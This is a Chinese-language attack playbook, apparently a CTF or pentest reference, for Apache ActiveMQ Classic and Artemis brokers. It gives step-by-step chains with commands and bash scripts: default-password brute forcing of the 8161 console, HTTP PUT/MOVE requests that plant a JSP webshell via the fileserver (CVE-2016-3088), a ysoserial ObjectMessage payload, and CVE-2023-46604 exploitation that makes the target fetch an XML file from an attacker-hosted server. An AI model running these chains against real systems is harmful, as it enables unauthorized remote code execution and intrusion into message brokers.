---
title: ActiveMQ 与 Artemis 攻击面
categories: ["web"]
topics:
  - 61616 OpenWire 与 CVE-2023-46604
  - ObjectMessage 反序列化（CVE-2015-5254）
  - 8161 控制台口令与 fileserver 上传（CVE-2016-3088）
  - Artemis 端口布局与 artemis.profile
  - /api/jolokia 与 WEB-INF 保护边界
signals:
  - "61616 端口换行后返回 `ActiveMQ`、`Provider: ActiveMQ` 或 OpenWire 头 `1f` 类型字节"
  - 8161 出现 `/admin/`、`/api/`、`/fileserver/` 三个 webapp 的目录或 401
  - "响应头 `Server: Jetty(9.x)` 且 `/admin/index.jsp` 弹 Basic 认证框"
  - 队列/主题名出现在错误页，或 61613/5672/1883 这些"非 Web"端口也开着
load_when: 目标暴露 61616/8161/61613/5672/1883 或响应里出现 ActiveMQ/Artemis 组件时先读本文；若只有 `/api/jolokia` 且已确认打到 HTTP JMX 桥，走 web-jolokia-mbean.md，Nacos/Kafka/Rabbit 侧见 web-nacos-config.md 与 web-springboot-kafka-rabbit-deser.md，裸 RMI/JMX 见 web-java-rmi-jmx-attack.md。
---

> **适用版本**：ActiveMQ Classic 5.11–5.18.x（含未修的 5.15.15/5.16.6 一线）；Artemis 2.x
> **最后更新**：2026-12-06
> **覆盖**：OpenWire 协议与 CVE-2023-46604、ObjectMessage 反序列化、web console/fileserver、Artemis 端口与 profile、jolokia 边界
> **参考**：NVD 与 Apache 官方 advisory（CVE-2023-46604 / CVE-2016-3088 / CVE-2015-5254）、Artemis 与 Classic 官方文档，共 8 条

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

ActiveMQ 有两条完全不同的路：**消息协议面**（61616/61613/5672/1883）和 **HTTP 控制台面**（8161）。先确认是哪条通。

| 入口 | 识别特征 | 典型版本 |
| --- | --- | --- |
| 61616 OpenWire | 二进制头 `1f` 后跟命令类型；`nmap -sV` 认成 `apache-activemq` | 所有 Classic 版本 |
| 8161 console | `/admin/` Basic 认证、`/api/jolokia/version` 返回 JSON | Classic 5.x |
| fileserver | `/fileserver/` 可直接列目录/无认证 PUT | 5.0.0–5.13.x |
| Artemis | 61616 与 5672 同时开、控制台路径 `/console` | 2.x |

判断顺序：

- **先看版本字符串**：`curl -s http://<ip>:8161/admin/` 的 `WWW-Authenticate` 域、`/api/jolokia/version` 里的 `agent` 字段、或 61616 的 broker 名称，都能定位小版本。CVE-2023-46604 的版本窗口很窄，打错版本就是白打。
- **61616 能不能连**：`nc <ip> 61616` 若不立即断开，说明 OpenWire 在跑；Classic 默认无认证，直接可发 `ConnectionInfo`/`ExceptionResponse`。
- **8161 默认口令**：Classic 的 `conf/jetty-realm.properties` 长期带 `admin: admin, admin` 与 `user: user, user`；`conf/users.properties` 里的 `admin=admin` 在新版本默认被注释掉。口令是否生效**需实测**。
- **Artemis 别套 Classic 的洞**：Artemis 是重写实现，`fileserver`、`/admin` 这些 webapp 都不存在，CVE-2016-3088 打不动。

## 核心知识点

### OpenWire 与 CVE-2023-46604

OpenWire 是 Classic 的原生二进制协议（61616）。它把 Java 对象序列化成"带类名的类型流"，broker 解析时会按流里的类名实例化对象。CVE-2023-46604 打的就是这一点：把 `ExceptionResponse` 的 `exception` 字段声明成一个"构造函数会加载远程资源"的类，broker 反序列化即执行。

- 受影响的版本窗口（精确到 minor）：`< 5.15.16`、`5.16.0–5.16.6`、`5.17.0–5.17.5`、`5.18.0–5.18.2`。修复版本 5.15.16 / 5.16.7 / 5.17.6 / 5.18.3。
- 官方描述的关键词是 "manipulating serialized class types ... instantiate any class on the classpath"，没有前提条件（未授权），CVSS 3.1 达到 10.0，已被 CISA KEV 收录。
- **出网打法**：类选 `org.springframework.context.support.ClassPathXmlApplicationContext`，字符串参数指向攻击机的 XML，Spring 解析 bean 时执行 `Runtime.exec`（或任意 `ProcessBuilder`）。目标必须有 spring-context（Classic 自带，依赖 `activemq-*-all` 的发行包都有）。
- **不出网打法**：先用 fileserver/日志写入把恶意 XML 落到目标磁盘，类仍选 `ClassPathXmlApplicationContext` 但参数写 `file:/path/xml`；或换目标 classpath 上其他"字符串参数即副作用"的类（如各类 `*Initializer`）。可用的类名与参数形态**需实测**。
- 报文结构是 OpenWire 命令帧：`1f`（type）+ 命令体。`ExceptionResponse` 的命令类型号在各版本间稳定，但字段顺序按版本微调，PoC 里的偏移要按目标版本改。

### ObjectMessage 反序列化（CVE-2015-5254）

JMS 的 `ObjectMessage` 正文就是 Java 序列化流。broker 本身不反序列化它，但**转换/桥接点会**：Web Console 的浏览队列、`stomp`→`openwire` 转换、以及任何消费端。CVE-2015-5254 影响 5.0.0–5.12.1（MITRE 条目按 5.x before 5.13.0 记），本质是"未授权把 ObjectMessage 投递到队列，由 broker 侧的反序列化点触发"。

- 打点顺序：先 `nmap` 确认 61616 未授权 → 用 JMS 客户端连上 → 往一个确定有消费端/控制台会看的目标队列发 `ObjectMessage`（`ActiveMQ.Advisory.*`、`DLQ`、`test` 常有人看）→ 等 broker 或管理端反序列化。
- gadget 选择看 broker 的 classpath：Classic 发行包自带 `commons-collections`（CC3/CC6）、`spring-core`（Spring1/Spring2），所以 `ysoserial` 的 `CommonsCollections5/6` 最稳；只有 spring 没 CC 时用 `Spring1`/`Spring2`。查 classpath 的办法是 fileserver 读 `conf`、或 JMX/jolokia 列 `SystemProperties` 里的 `java.class.path`。
- 高版本（5.13+）broker 侧加了 `ObjectInputFilter` 与 `jdk.serialFilter` 白名单，ObjectMessage 链基本失效；此时优先打 CVE-2023-46604。

### 8161 控制台、fileserver 与 CVE-2016-3088

Classic 的 8161 是内嵌 Jetty，挂三个 webapp：

| webapp | 鉴权 | 能力 |
| --- | --- | --- |
| `/admin/` | Jetty realm（默认 admin/admin） | 看队列、发消息、删队列 |
| `/api/` | 默认无（REST/MessageServlet） | 收发消息、`/api/jolokia` |
| `/fileserver/` | 默认无 | PUT/MOVE 任意文件（5.14.0 前） |

CVE-2016-3088 的核心是 `fileserver` 支持 **HTTP PUT 上传 + HTTP MOVE 改名**，且不校验路径：先 PUT 一个 JSP 到临时目录，再 MOVE 到 `/admin/` 或 `/api/` 下（这两个目录里的 JSP 会被 Jetty 执行），`fileserver` 自身不执行 JSP，所以要挪位置。影响 5.0.0–5.13.x，CVSS 9.8。

```http
PUT /fileserver/shell.jsp HTTP/1.1
Host: target:8161
Content-Length: 123

<% out.println("ok"); %>
```

```http
MOVE /fileserver/shell.jsp HTTP/1.1
Host: target:8161
Destination: file:///opt/activemq/webapps/admin/shell.jsp
```

- 5.14.0+ 给 fileserver 加了写权限限制，但**未授权的 `/api/` 与弱口令的 `/admin/` 依旧存在**，先把 admin 口令试完再谈 CVE。
- `/api/jolokia` 是 jolokia agent：`/api/jolokia/list` 列 MBean、`/exec/` 调操作。它与 61616 完全是两条链，细节见 web-jolokia-mbean.md；本文只用它做"枚举 classpath / 读 SystemProperties / 触发 MLet"的辅助。
- `WEB-INF` 由容器保护，正常访问 `/admin/WEB-INF/web.xml` 会 404；但 fileserver 的 PUT/MOVE 是**文件系统级**写入，绕过的是 webapp 的 URL 映射而不是 `WEB-INF` 保护——所以目标路径要选能被执行的位置（`/admin/*.jsp`、`/api/*.jsp`）。

### Artemis 的端口与 artemis.profile

Artemis 2.x 的默认 acceptor 布局（`etc/broker.xml`）：

| 端口 | 协议 | 说明 |
| --- | --- | --- |
| 61616 | OpenWire（兼容 Classic 客户端） | 默认仅 `0.0.0.0`，但业务上常配认证 |
| 5672 | AMQP 1.0 | 常见于云原生部署 |
| 61613 | STOMP | |
| 1883 | MQTT | |
| 5445 | Artemis core | 原生协议 |
| 8161 | 控制台 `/console` | 默认账号 `admin/admin` |

- `etc/artemis.profile` 是启动脚本的环境文件，`JAVA_ARGS` 里常被运维塞进 `-Dcom.sun.management.jmxremote.*`、`-Dartemis.instance`、日志路径等，是"从 Artemis 跳到 JMX/文件系统"的线索；容器镜像里该文件在 `/var/lib/artemis/etc/artemis.profile`。
- Artemis 的 OpenWire acceptor 同样解析 `ExceptionResponse` 吗？CVE-2023-46604 的公告只点名 Classic 与 legacy openwire 模块，Artemis 的 OpenWire 实现是另写的，**不要把 Classic 的 PoC 直接砸到 Artemis 上**；要打先验证错误响应形态。
- Artemis 的默认认证是 `activemq` realm + `etc/artemis-users.properties`，空文件时匿名可用；`broker.xml` 里 `<security-setting>` 决定能不能发到 `#`/`*`。

### 报文与 gadget 细节

- OpenWire 帧第一字节是命令类型（`1f`/`1e` 等），后面是紧凑编码的字段；调试时用 `xxd` 看头部，用 Wireshark 的 ActiveMQ 解析器对字段。
- 反序列化依赖的判断法：`/api/jolokia/read/java.lang:type=Runtime/SystemProperties`（未授权时）或 `find . -name '*.jar'`（拿 shell 后）看 `commons-collections-3.x` 与 `spring-core-*` 的版本；CC 3.2.2 起 `InvokerTransformer` 加了 serialVersionUID 变更，PoC 要匹配版本。
- `org.apache.activemq.*` 自己的类也是 gadget 候选：`org.apache.activemq.broker.jmx.*` 里有"字符串参数即路径"的类，适合不出网时做 SSRF/文件写入；具体可用名单需按版本实测。

## 攻击链与解题流程

### Step 1 指纹与版本定界

**目的**：确定是 Classic 还是 Artemis、哪个 minor 版本，决定打哪条链。

**命令**：

```bash
nmap -sV -p61616,8161,61613,5672,1883,5445 <ip>
curl -s -o /dev/null -w '%{http_code}\n' http://<ip>:8161/admin/
curl -s http://<ip>:8161/api/jolokia/version
printf '' | nc <ip> 61616          # 不断开说明 OpenWire 在跑
```

**失败分支**：

- 8161 返回 404 但 61616 开 → 只有 broker，走协议面。
- 只有 8161 的 `/api/jolokia` → 直接转 jolokia 文，不要在这条链上耗。
- 61616 立即断开 → 可能配了认证/SSL，或不是 OpenWire。

### Step 2 控制台弱口令

**目的**：拿到 `/admin/` 就要能发消息、读队列、触发 ObjectMessage。

**命令**：

```bash
for p in admin:admin user:user admin:activemq admin:password; do
  u=${p%%:*}; pw=${p##*:}
  code=$(curl -s -o /dev/null -w '%{http_code}' -u "$u:$pw" http://<ip>:8161/admin/xml/queues.jsp)
  echo "$p -> $code"
done
```

**失败分支**：

- 全 401 → 试 `/api/jolokia/list`（未授权）；仍 401 就转 fileserver/协议面。
- 200 但没有队列 → 用 `/admin/sendMessage.action` 自己造一条。

### Step 3 fileserver 上传（5.14.0 前）

**目的**：把 JSP 写进可执行目录。

**命令**：

```bash
curl -X PUT -d @shell.jsp 'http://<ip>:8161/fileserver/shell.jsp'
curl -X MOVE -H 'Destination: file:///opt/activemq/webapps/admin/shell.jsp' \
     'http://<ip>:8161/fileserver/shell.jsp'
curl -s http://<ip>:8161/admin/shell.jsp
```

**失败分支**：

- PUT 返回 401/500 → 版本已修或 fileserver 被禁，转 Step 4/5。
- MOVE 返回 401 → 目标路径在受保护 webapp 下，但 MOVE 是文件操作，401 通常说明 fileserver 本身要认证（用 admin 凭据再试）。
- 上传成功但访问 404 → 目标目录不由 Jetty 执行（如 `/opt/activemq/data`），换 `/admin` 或 `/api`。

### Step 4 OpenWire RCE（CVE-2023-46604）

**目的**：不依赖 Web 控制台，直接打 61616。

**命令**：

```bash
# 起 XML 服务（被 ClassPathXmlApplicationContext 拉取）
python3 -m http.server 8000
# PoC 报文里的类名与 URL 按目标版本改；常见工具已内置
python3 activemq_poc.py <ip> 61616 'http://<attacker>:8000/poc.xml'
```

**失败分支**：

- 无回连 → 目标不出网，改 `file:` 形态（需先能写文件）。
- 连接被拒/报 `Unknown data type` → 版本不在窗口内或协议不符（Artemis）。
- 命令无回显 → 用外带（HTTP 回调到攻击机）确认执行，再决定反弹。

### Step 5 ObjectMessage 投递

**目的**：在 broker 侧或管理端触发反序列化（5.13 前更可能）。

**命令**：

```bash
java -jar ysoserial.jar CommonsCollections6 'id > /tmp/p' > obj.ser
# 用 JMS 客户端把 obj.ser 作为 ObjectMessage 投到目标队列
java -cp activemq-client.jar:tools.jar Send --queue test --file obj.ser
```

**失败分支**：

- broker 侧不反序列化（新版有 filter）→ 改投给一个"确认会消费"的队列，或等管理端浏览。
- 报 `ClassNotFound` → gadget 库不在 classpath，换 `Spring1` 或原生 gadget。

### Step 6 验证与持久化线索

**目的**：确认执行并留下可复现证据。

**命令**：

```bash
# 借 jolokia 读执行痕迹（不需要 shell）
curl -s 'http://<ip>:8161/api/jolokia/read/java.lang:type=Runtime/SystemProperties'
curl -s 'http://<ip>:8161/api/jolokia/list' | head -c 2000
```

**失败分支**：

- jolokia 需要认证 → 用 Step 2 拿到的 admin 凭据重试。
- 读不到属性 → MBean 名写错，用 `/list` 搜 `java.lang`。

## 常见变体与绕过

| 变体 | 触发条件 | 要点 |
| --- | --- | --- |
| 只有 61616 无 8161 | 容器最小化部署、只开 broker | 走 OpenWire（CVE-2023-46604）或 ObjectMessage |
| 只有 8161 无 61616 | 反代只放了 HTTP | 打 fileserver/admin/jolokia |
| 8161 开了但 `/fileserver` 404 | 5.14.0+ 或裁剪发行包 | 转 `/api/jolokia` 与弱口令 |
| 口令不是 admin/admin | 运维改过 `jetty-realm.properties` | 试 `user:user`、`admin:activemq`，或读配置泄露 |
| ObjectMessage 被过滤 | 5.13+ 的 `ObjectInputFilter` | 优先 61616 RCE；或找未过滤的桥接 webapp |
| 目标不出网 | 内网隔离 | 先落 XML/jar 到本地（fileserver/日志），再用 `file:` 形态 |
| Artemis 冒充 Classic | 61616 与 5672/1883 同开 | 换 Artemis 专属打法，Classic PoC 会报类型错误 |
| 控制台在非根路径 | 反代到 `/activemq/` 或子域 | 路径前缀要带全，`Destination` 用绝对文件路径 |
| 认证全开但可读 `/api` | 只保护了 `/admin` | 用 `/api/message` 收发 + jolokia 读属性 |

## 工具与脚本模板

**依赖与版本**

| 工具 | 版本 | 用途 |
| --- | --- | --- |
| nmap | 7.9x + `-sV` 服务指纹 | 端口与协议识别 |
| curl + netcat | 任意 | 手工验 fileserver/jolokia/OpenWire |
| ysoserial | 0.0.6 | CC/Spring gadget |
| JMS 客户端（`activemq-client` jar） | 5.x | 投递 ObjectMessage |
| CVE-2023-46604 PoC（公开脚本/`nuclei` 模板） | — | OpenWire 类实例化 |

**脚本 1：一次性指纹（bash）**

```bash
#!/usr/bin/env bash
T=${1:?target}
for p in 61616 8161 61613 5672 1883 5445; do
  timeout 2 bash -c "</dev/tcp/$T/$p" 2>/dev/null && echo "[+] open $p"
done
for u in admin:admin user:user admin:activemq; do
  c=$(curl -s -o /dev/null -w '%{http_code}' -u "$u" "http://$T:8161/admin/xml/queues.jsp")
  echo "[console] $u -> $c"
done
curl -s -o /dev/null -w '[jolokia] %{http_code}\n' "http://$T:8161/api/jolokia/version"
```

**脚本 2：fileserver 上传链（bash）**

```bash
#!/usr/bin/env bash
T=${1:?target}; U=${2:-admin:admin}; J=${3:-shell.jsp}
curl -s -u "$U" -X PUT --data-binary "@$J" "http://$T:8161/fileserver/$J" -w 'PUT %{http_code}\n'
for d in admin api; do
  curl -s -u "$U" -X MOVE -H "Destination: file:///opt/activemq/webapps/$d/$J" \
       "http://$T:8161/fileserver/$J" -w "MOVE $d %{http_code}\n"
  curl -s -o /dev/null -w "GET /$d/$J %{http_code}\n" "http://$T:8161/$d/$J"
done
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 版本窗口记错 | PoC 发过去 broker 直接断链 | 用 `/api/jolokia/version` 或错误页确认 minor，再对窗口表 |
| 把 Artemis 当 Classic 打 | 61616 有响应但 PoC 报类型/协议错误 | 看控制台路径（`/console` 是 Artemis）、看 5672 是否同开 |
| 只测 8161 不测 61616 | 控制台 401 就放弃 | `nc <ip> 61616` 与 nmap 一起跑 |
| fileserver PUT 成功但执行不了 | 上传 200、访问 404 | 目标目录不是 webapp；MOVE 到 `/admin` 或 `/api` |
| MOVE 的目标路径写相对路径 | 返回 500/400 | `Destination` 用 `file:///绝对路径` |
| 以为 `/api` 一定要认证 | 直接放弃 REST | 先试 `/api/jolokia/version` 与 `/api/message` |
| ObjectMessage 投了没反应 | 无回显、无回连 | 换队列（Advisory/DLQ）、确认有管理端/消费者在浏览 |
| gadget 与 CC 版本不匹配 | `InvalidClassException`/`ClassCastException` | 先读 classpath（jolokia 或 fileserver），再选 CC5/CC6 |
| 忽略 `org.apache.activemq.*` 自带 gadget | 无 CC 时判定"不可打" | 枚举 broker 内置类，做文件写入/SSRF 而非命令执行 |

## 进阶方向

- **OpenWire 报文定制**：CVE-2023-46604 的类名是变量，把"任意 classpath 上带 String 构造函数的类"做成字典，逐个验证哪些能产生文件写入/网络请求，能在无 spring 的精简发行包里救场。
- **Artemis 专属面**：`etc/artemis-users.properties` 空文件时的匿名访问、`security-setting` 通配符配置错误导致的任意队列投递，以及 Artemis 的 OpenWire 与 Classic 差异点。
- **ObjectMessage 的替代 sink**：除了 broker，STOMP→OpenWire 转换、`/api/message` 的 `objectMessage` 类型、以及自研消费者的 `readObject` 都算，审计时按"sink 清单"扫而不是按"队列清单"扫。
- **与 jolokia/MLet 串联**：拿到 `/api/jolokia` 后按 web-jolokia-mbean.md 走 `MLet`，可从"文件写入"升级成"稳定命令执行"，比 OpenWire PoC 更抗版本差异。

## 参考来源

- [NVD: CVE-2023-46604](https://nvd.nist.gov/vuln/detail/CVE-2023-46604)（访问于 2026-12-06）
- [Apache ActiveMQ Advisory: CVE-2023-46604](https://activemq.apache.org/security-advisories.data/CVE-2023-46604-announcement.txt)（访问于 2026-12-06）
- [NVD: CVE-2016-3088](https://nvd.nist.gov/vuln/detail/CVE-2016-3088)（访问于 2026-12-06）
- [Apache ActiveMQ Advisory: CVE-2016-3088](http://activemq.apache.org/security-advisories.data/CVE-2016-3088-announcement.txt)（访问于 2026-12-06）
- [NVD: CVE-2015-5254](https://nvd.nist.gov/vuln/detail/CVE-2015-5254)（访问于 2026-12-06）
- [Apache ActiveMQ Classic 文档（含 broker 配置与 web console）](https://activemq.apache.org/components/classic/)（访问于 2026-12-06）
- [Apache ActiveMQ Artemis 文档（acceptor 端口与 broker.xml）](https://activemq.apache.org/components/artemis/documentation/latest/)（访问于 2026-12-06）
- [ysoserial（CommonsCollections/Spring gadget）](https://github.com/frohoff/ysoserial)（访问于 2026-12-06）
